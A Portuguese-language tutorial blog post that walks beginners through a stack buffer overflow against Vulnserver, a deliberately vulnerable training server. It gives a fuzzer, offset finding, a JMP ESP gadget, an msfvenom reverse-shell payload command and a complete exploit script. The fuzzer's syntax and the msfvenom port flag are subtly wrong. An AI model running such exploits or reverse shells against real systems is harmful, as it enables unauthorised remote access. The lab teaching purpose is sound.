---
layout: post
title: 'Primeiros passos em Buffer Overflow (BoF)'
lang: "pt-BR"
date: 2026-12-03
description: "Buffer overflow (BoF) acontece quando um programa grava em um buffer mais dados do que ele comporta. Os bytes que sobram vão parar na memória vizinha e sobrescrevem o que estiver lá, como variáveis, ponteiros ou o endereço de retorno de uma função. Um atacante que controla esses dados pode mudar o fluxo de execução do programa e, em muitos casos, executar código arbitrário."
tags: ["Reverse Engineering", "Cybersecurity", "Exploitation"]
---

## Introdução

Buffer overflow (BoF) ocorre quando um programa grava em um buffer mais dados do que ele deveria comportar. O excedente desses dados sobrescreve a memória "vizinha", que pode conter variáveis, ponteiros ou o endereço de retorno de uma função. Se o atacante controla esses dados, ele pode desviar o fluxo de execução e, em muitos casos, executar código arbitrário (ou seja, controle total sobre o programa e/ou o seu servidor).

Este é um guia passo a passo para quem está começando em exploitation, baseado no repositório <a href="https://github.com/ayarana/vulnserver" target="_blank" rel="noopener">Vulnserver</a>. Clone o repositório para acompanhar o guia, que nasceu como um Jupyter Notebook. O notebook continua lá, junto com o código-fonte do Vulnserver, a aplicação que vamos explorar.

O vulnserver serve para mostrar os primeiros passos da exploração de um buffer overflow baseado em stack (pilha). Ele é um servidor TCP simples que escuta na porta 9999 e pede um nome (só faz isso).

O `vulnserver.c` tem vários comentários para ajudar você a entender o que acontece. O código é quase uma cópia da página [Complete Winsock Server Code](https://learn.microsoft.com/en-us/windows/win32/winsock/complete-server-code) da Microsoft.

Para acompanhar, você precisa de noções básicas de C, Python 3 e Assembly, e de alguma prática com um debugger, como o Immunity Debugger ou o x32dbg. Eu uso o x32dbg com o plugin `mona.py`[^mona]. Ter prática aqui quer dizer saber colocar breakpoints, executar o código passo a passo e olhar a memória e os registradores, mesmo sem entender ainda tudo o que aparece.[^reversing]

Além disso, este guia pressupõe que o DEP (Data Execution Prevention, ou Prevenção de Execução de Dados) esteja desabilitado na máquina que executa o Vulnserver. O DEP é um mecanismo de proteção que impede a execução de código em áreas da memória destinadas ao armazenamento de dados. Para fins didáticos, ao estudar técnicas fundamentais de exploração, o guia considera o DEP desabilitado.

**Para desabilitar o DEP, siga estas etapas (recomenda-se usar uma máquina virtual)**:

Acesse `Configurações` > `Atualização e Segurança` > `Segurança do Windows` > `Controle de aplicativos e navegador` > `Configurações de proteção contra exploits` > defina `Prevenção de Execução de Dados (DEP)` como `Desativado por padrão` e reinicie sua máquina virtual.

O objetivo aqui é estabelecer uma conexão com um reverse shell.

Então, vamos começar!

## Entendendo a falha

Considerando que você esteja usando Windows e tenha um debugger instalado, começaremos entendendo como fazer o servidor responder com uma falha.

Aqui podemos ver o `vulnserver` em execução normal, aguardando uma conexão:

![vulnserver running](/assets/images/2026-12-03-primeiros-passos-em-buffer-overflow/vulnserver-1.png)

E aqui podemos ver o momento em que um cliente se conecta a ele:

![connection sent](/assets/images/2026-12-03-primeiros-passos-em-buffer-overflow/vulnserver-2.png)

O servidor aceita a conexão:

![server accepts the connection](/assets/images/2026-12-03-primeiros-passos-em-buffer-overflow/vulnserver-3.png)

Agora vamos escrever um script de fuzzing que envia ao servidor quantidades cada vez maiores de dados aleatórios até ele falhar. Assim descobrimos quantos bytes são necessários para fazer o Bof.

O <a href="https://github.com/ayarana/vulnserver/blob/main/guide.ipynb" target="_blank" rel="noopener">guia do repositório</a> é um Jupyter Notebook, então com a aplicação rodando, você pode executar o código abaixo direto no notebook, sem copiá-lo para um arquivo.

```python
"""
Exemplo de um simples fuzzer de buffer overflow.
Faz o servidor falhar com X bytes. O script exibe o número de bytes que provavelmente causou o BoF.
"""
import socket, time, struct

buffer_size = 600
ip = "192.168.15.16" # Altere para o IP do seu alvo
port = 9999

while buffer_size < 20000:
    try:
        sock = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
        sock.connect((ip, port))

        junk = b"A" * buffer_size
        print("Trying with %s bytes" % buffer_size)

        sock.send(junk)
        response = sock.recv(1024)

        buffer_size += 100
        time.sleep(2)

    except ConnectionResetError:
        print(f"Buffer likely overflowed at {buffer_size} bytes")
        break
    except ConnectionAbortedError:
        print(f"Buffer likely overflowed at {buffer_size} bytes")
        break
    except Exception as e:
        print(f"Error: {e}")
        break
finally:
    if sock:  
        sock.close()
```

## Encontrando o deslocamento (offset)

Podemos então determinar que o servidor falha com aproximadamente 600 bytes. Se o executarmos com a aplicação conectada a um debugger, poderemos observar o EIP (registrador ponteiro de instrução) sendo sobrescrito:

![EIP overwritten](/assets/images/2026-12-03-primeiros-passos-em-buffer-overflow/x32dbg-1.png)

Com essas informações, podemos usar o Mona ou a ferramenta `pattern_create` do Metasploit para criar um "padrão único", ou sequência, de 700 bytes. Essa sequência ajuda a identificar o offset exato em que ocorre o BoF.

Usando o `pattern_create` do Metasploit:

```bash
/usr/share/metasploit-framework/tools/exploit/pattern_create.rb -l 700 Aa0Aa1Aa2Aa3Aa4Aa5Aa6Aa7Aa8Aa9Ab0Ab1Ab2Ab3Ab4Ab5Ab6Ab7Ab8Ab9Ac0Ac1Ac2Ac3Ac4Ac5Ac6Ac7Ac8Ac9Ad0Ad1Ad2Ad3Ad4Ad5Ad6Ad7Ad8Ad9Ae0Ae1Ae2Ae3Ae4Ae5Ae6Ae7Ae8Ae9Af0Af1Af2Af3Af4Af5Af6Af7Af8Af9Ag0Ag1Ag2Ag3Ag4Ag5Ag6Ag7Ag8Ag9Ah0Ah1Ah2Ah3Ah4Ah5Ah6Ah7Ah8Ah9Ai0Ai1Ai2Ai3Ai4Ai5Ai6Ai7Ai8Ai9Aj0Aj1Aj2Aj3Aj4Aj5Aj6Aj7Aj8Aj9Ak0Ak1Ak2Ak3Ak4Ak5Ak6Ak7Ak8Ak9Al0Al1Al2Al3Al4Al5Al6Al7Al8Al9Am0Am1Am2Am3Am4Am5Am6Am7Am8Am9An0An1An2An3An4An5An6An7An8An9Ao0Ao1Ao2Ao3Ao4Ao5Ao6Ao7Ao8Ao9Ap0Ap1Ap2Ap3Ap4Ap5Ap6Ap7Ap8Ap9Aq0Aq1Aq2Aq3Aq4Aq5Aq6Aq7Aq8Aq9Ar0Ar1Ar2Ar3Ar4Ar5Ar6Ar7Ar8Ar9As0As1As2As3As4As5As6As7As8As9At0At1At2At3At4At5At6At7At8At9Au0Au1Au2Au3Au4Au5Au6Au7Au8Au9Av0Av1Av2Av3Av4Av5Av6Av7Av8Av9Aw0Aw1Aw2Aw3Aw4Aw5Aw6Aw7Aw8Aw9Ax0Ax1Ax2A
```

Ao executar nosso fuzzer novamente, podemos ver que o EIP é sobrescrito com `35724134`:

```python
ip = "192.168.15.16"
port = 9999

junk = b"Aa0Aa1Aa2Aa3Aa4Aa5Aa6Aa7Aa8Aa9Ab0Ab1Ab2Ab3Ab4Ab5Ab6Ab7Ab8Ab9Ac0Ac1Ac2Ac3Ac4Ac5Ac6Ac7Ac8Ac9Ad0Ad1Ad2Ad3Ad4Ad5Ad6Ad7Ad8Ad9Ae0Ae1Ae2Ae3Ae4Ae5Ae6Ae7Ae8Ae9Af0Af1Af2Af3Af4Af5Af6Af7Af8Af9Ag0Ag1Ag2Ag3Ag4Ag5Ag6Ag7Ag8Ag9Ah0Ah1Ah2Ah3Ah4Ah5Ah6Ah7Ah8Ah9Ai0Ai1Ai2Ai3Ai4Ai5Ai6Ai7Ai8Ai9Aj0Aj1Aj2Aj3Aj4Aj5Aj6Aj7Aj8Aj9Ak0Ak1Ak2Ak3Ak4Ak5Ak6Ak7Ak8Ak9Al0Al1Al2Al3Al4Al5Al6Al7Al8Al9Am0Am1Am2Am3Am4Am5Am6Am7Am8Am9An0An1An2An3An4An5An6An7An8An9Ao0Ao1Ao2Ao3Ao4Ao5Ao6Ao7Ao8Ao9Ap0Ap1Ap2Ap3Ap4Ap5Ap6Ap7Ap8Ap9Aq0Aq1Aq2Aq3Aq4Aq5Aq6Aq7Aq8Aq9Ar0Ar1Ar2Ar3Ar4Ar5Ar6Ar7Ar8Ar9As0As1As2As3As4As5As6As7As8As9At0At1At2At3At4At5At6At7At8At9Au0Au1Au2Au3Au4Au5Au6Au7Au8Au9Av0Av1Av2Av3Av4Av5Av6Av7Av8Av9Aw0Aw1Aw2Aw3Aw4Aw5Aw6Aw7Aw8Aw9Ax0Ax1Ax2A"


try:
    sock = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
    sock.connect((ip, port))


    sock.send(junk)
    response = sock.recv(1024)
    
except Exception as e:
    print(f"Error: {e}")
finally:
    if sock:  
        sock.close()
```

![EIP overwritten with pattern](/assets/images/2026-12-03-primeiros-passos-em-buffer-overflow/x32dbg-2.png)

Quando convertemos `35724134` de hexadecimal para ASCII, obtemos `4Ar5`.

```python
hex_code = struct.pack("I", 0x35724134)
print(hex_code.decode())
```

```text
4Ar5
```

Podemos usar o Mona ou o `pattern_offset` do Metasploit para encontrar o offset exato de `4Ar5` na nossa sequência. Usei o Mona pra isso, e ele retornou o valor 524 como offset.

![pattern offset](/assets/images/2026-12-03-primeiros-passos-em-buffer-overflow/pattern_offset.png)

Agora sabemos que não eram entre 600 e 700 bytes, mas exatamente 524 bytes até sobrescrever o EIP.

Que tal testar uma sequência de letras `A` para verificar o controle do EIP com letras B?

```python
ip = "192.168.15.16"
port = 9999

junk = b"A" * 524 + b"BBBB"


try:
    sock = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
    sock.connect((ip, port))


    sock.send(junk)
    response = sock.recv(1024)
    
except Exception as e:
    print(f"Error: {e}")
finally:
    if sock:  
        sock.close()
```

Sim, funciona :) conseguimos controlar o EIP com as letras B:

![EIP controlled with Bs](/assets/images/2026-12-03-primeiros-passos-em-buffer-overflow/x32dbg-3.png)

## Lidando com gadgets e badchars

Em seguida, finalmente conseguimos preparar nosso shellcode. Mas Houston… we have a problem![^houston] O "endereço" do EIP é 42424242, que não é um endereço válido. Mesmo que colocássemos o shellcode no lugar das letras B, ainda não conseguiríamos executá-lo, pois o EIP precisa apontar para um endereço válido para que uma instrução seja executada. Isso significa que o EIP precisa apontar para o endereço em que nosso shellcode está localizado, e não para o conteúdo do shellcode diretamente.

Para resolver isso, precisamos de uma forma de redirecionar o fluxo de execução para o shellcode. Uma técnica comum é usar uma instrução JMP ESP, que salta para o endereço no registrador ESP (o ponteiro da stack). Colocando o shellcode na pilha, essa instrução passa a executá-lo ao chegar nele.

O ESP aponta para o topo da stack. Ao sobrescrever o EIP com o endereço de uma instrução JMP ESP de algum módulo carregado, e colocar o shellcode logo depois dela na pilha, o shellcode fica no topo e é executado quando o processador chega ao JMP ESP.

E como inserimos o endereço de uma instrução JMP ESP no EIP? 

🌺✨ Com um gadget! ✨🌺

Gadgets são pequenas sequências de instruções que terminam com uma instrução de retorno. Eles ficam no código de módulos carregados, e servem para manipular o fluxo de execução, desde que o módulo não tenha proteções como ASLR[^aslr] ou DEP[^dllvuln].

Enfim, além disso, também precisamos prestar atenção aos caracteres inválidos (badchars). Eles são bytes que podem interferir na entrega ou na execução do payload. Entre os badchars comuns estão o byte nulo (`\x00`), a quebra de linha/line feed (`\x0a`) e o carriage return (`\x0d`). Por exemplo, eles podem encerrar strings antes da hora. É importante identificar e evitar esses caracteres no shellcode e nos endereços utilizados, inclusive no endereço do gadget.

Se estiver usando o Mona, você pode checar os módulos com o comando `!mona modules` (ou `mona.mona('modules')`, se estiver usando x32dbg). Procure módulos desprotegidos:

![mona modules](/assets/images/2026-12-03-primeiros-passos-em-buffer-overflow/mona-modules.png) 

Em seguida, com `!mona jmp -r esp -m <module_name>` (ou `mona.mona('jmp -r esp -m <module_name>')` no x32dbg), você pode procurar instruções JMP ESP nesse módulo.

![mona jmp esp](/assets/images/2026-12-03-primeiros-passos-em-buffer-overflow/mona-jmp-esp.png) 

Pronto! 🎉 Encontramos uma instrução JMP ESP no endereço `0x08081480`, no módulo `serverdll.dll`, e ele não contém badchars!

Agora podemos sobrescrever o EIP com `0x08081480` (no formato little-endian, ou seja `\x80\x14\x08\x08`) e colocar o nosso shellcode logo depois dele.

Para preparar nosso shellcode, podemos usar ferramentas como o `msfvenom`[^msfvenom]. Por exemplo, para criar um payload de reverse shell que se conecta de volta à nossa máquina pela porta 4444, podemos usar o comando a seguir:

```bash
msfvenom -p windows/shell_reverse_tcp LHOST=192.168.15.19 PORT=4444 -f python -b "\x00\x0a\x0d"
```
Esse comando gera shellcode no formato certo para o Python, evitando os badchars `\x00`, `\x0a` e `\x0d`.

<div class="aviso">
<strong>importante:</strong> não confunda este payload com <code>windows/shell/reverse_tcp</code>, visto que o último é um staged payload que nós não queremos usar aqui.
</div>

## Juntando tudo

É uma boa prática adicionar um NOP sled (uma sequência de bytes `\x90`) antes do shellcode. Isso aumenta as chances dar certo ao fornecer uma área com margem de erro maior para o JMP ESP[^tecnica].

Por fim, podemos reunir tudo no nosso script final. Vamos enviar  524 bytes para preencher, seguidos pelo endereço da instrução JMP ESP, depois por um NOP sled e, por último, pelo shellcode.

Agora, tente montar o código por conta própria:

```python
import socket, time, struct

ip = "" # IP da máquina que executa o Vulnserver
port = 9999

junk = b"" # preenchimento necessário para controlar o EIP

nop_sled = b"" # instruções NOP repetidas x vezes

jmp_esp_gadget = # endereço do gadget JMP ESP usando struct.pack

shellcode = b"" # blocos de shellcode gerados pelo msfvenom

try:
    sock = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
    sock.connect((ip, port))
    sock.send() 
    response = sock.recv(4096)  
except Exception as e:
    print(f"Error: {e}")
finally:
    if sock:  
        sock.close()
```

Abaixo temos um código pronto. Substitua o IP e o shellcode (`buf`). em seguida, com o Vulnserver em execução e o `nc` aberto aguardando conexões na porta 4444, execute o código abaixo:

```python
import socket, time, struct

ip = "" # preencha
port = 9999

junk = b"A" * 524

jmp_esp_gadget = struct.pack("I", 0x08081480)

nop_sled = b"\x90" * 24

buf =  b"" # preencha

try:
    sock = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
    sock.connect((ip, port))


    sock.send(junk + jmp_esp_gadget + nop_sled + buf)
    response = sock.recv(4096)
    
except Exception as e:
    print(f"Error: {e}")
finally:
    if sock:  
        sock.close()
```

O buffer é basicamente:

```mermaid 
flowchart LR
    A[524 bytes de preenchimento] --> B[gadget JMP ESP]
    B --> C[NOP sled]
    C --> D[Shellcode]
```


O funcionamento é o seguinte:

```mermaid 
flowchart TD
    A[Envia o buffer ~ 524 bytes de preenchimento + gadget jmp esp + nop sled + shellcode] --> B[O buffer sobrescreve o EIP com o endereço do gadget JMP ESP]
    B --> C[JMP ESP aponta para o NOP sled]
    C --> D[NOP sled desliza até o shellcode]
    D --> E[O shellcode é executado]
    E --> F[A reverse shell conecta de volta ao atacante ~ somos nós!]
    F --> G[O atacante consegue o acesso remoto]
```

Podemos ver que recebemos a reverse shell com sucesso:

![reverse shell](/assets/images/2026-12-03-primeiros-passos-em-buffer-overflow/reverse-shell.png)

## Conclusão

Você já viu os fundamentos de buffer overflow no Windows. A próxima etapa é entender melhor o fluxo de execução das aplicações e conhecer as proteções mais comuns.

~ 🕷️

[^mona]: Plugin feito pela Corelan para o Immunity Debugger e o x32dbg, que automatiza boa parte da análise de buffer overflow (achar módulos sem proteção, gadgets, badchars etc).
[^aslr]: Address Space Layout Randomization: embaralha os endereços de memória a cada execução, dificultando prever onde o código vai estar.
[^msfvenom]: Ferramenta do Metasploit Framework para gerar e codificar payloads e shellcode.
[^reversing]: Em breve devo fazer um guia de primeiros passos em engenharia reversa. Até lá, recomendo o guia do mente binária, que é excelente: <a href="https://mentebinaria.gitbook.io/engenharia-reversa/01-introducao" target="_blank" rel="noopener">Fundamentos de Engenharia Reversa</a>.
[^houston]: Referência a "Houston, we have a problem", frase (na verdade "Houston, we've had a problem") da missão Apollo 13.
[^dllvuln]: Existe uma DLL no próprio vulnserver sem ASLR nem DEP, colocada ali de propósito para fins didáticos ;)
[^tecnica]: Ou qualquer outra técnica usada para redirecionar o fluxo de execução.
